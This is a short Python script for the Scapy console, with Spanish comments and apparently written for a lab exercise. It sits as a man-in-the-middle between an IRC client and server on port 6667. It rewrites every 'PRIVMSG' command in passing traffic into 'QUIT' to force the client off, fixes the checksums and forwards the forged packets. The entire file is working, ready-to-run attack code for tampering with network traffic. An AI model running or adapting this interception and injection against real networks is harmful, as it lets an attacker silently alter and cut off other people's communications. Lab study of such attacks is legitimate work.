# mod_privmsg.py - MOD1: PRIVMSG -> QUIT (el servidor desconecta al cliente).
# Se CARGA dentro de la consola de Scapy, despues de definir a mano:
#   >>> cli, srv = "172.20.0.20", "172.20.0.10"
#   >>> mc, ms = getmacbyip(cli), getmacbyip(srv)
#   >>> yo = get_if_hwaddr(conf.iface)
# y luego:
#   >>> exec(open("mod_privmsg.py").read())

def mod_privmsg(p):
    if not (p.haslayer(IP) and p.haslayer(TCP)) or p[Ether].src == yo:
        return
    dst = ms if p[IP].dst == srv else (mc if p[IP].dst == cli else None)
    if dst is None:
        return
    if p.haslayer(Raw) and b"PRIVMSG" in p[Raw].load:
        c = p[Raw].load.replace(b"PRIVMSG", b"QUIT   ", 1)   # 7 bytes -> 7 bytes
        print("ORIG:", p[Raw].load, "-> MOD:", c)
        p[Raw].load = c
        del p[IP].len, p[IP].chksum, p[TCP].chksum
    sendp(Ether(dst=dst) / p[IP], verbose=0)

print("[*] MOD1 PRIVMSG -> QUIT activa. Ctrl+C para detener.")
sniff(filter="tcp port 6667", prn=mod_privmsg, store=0)
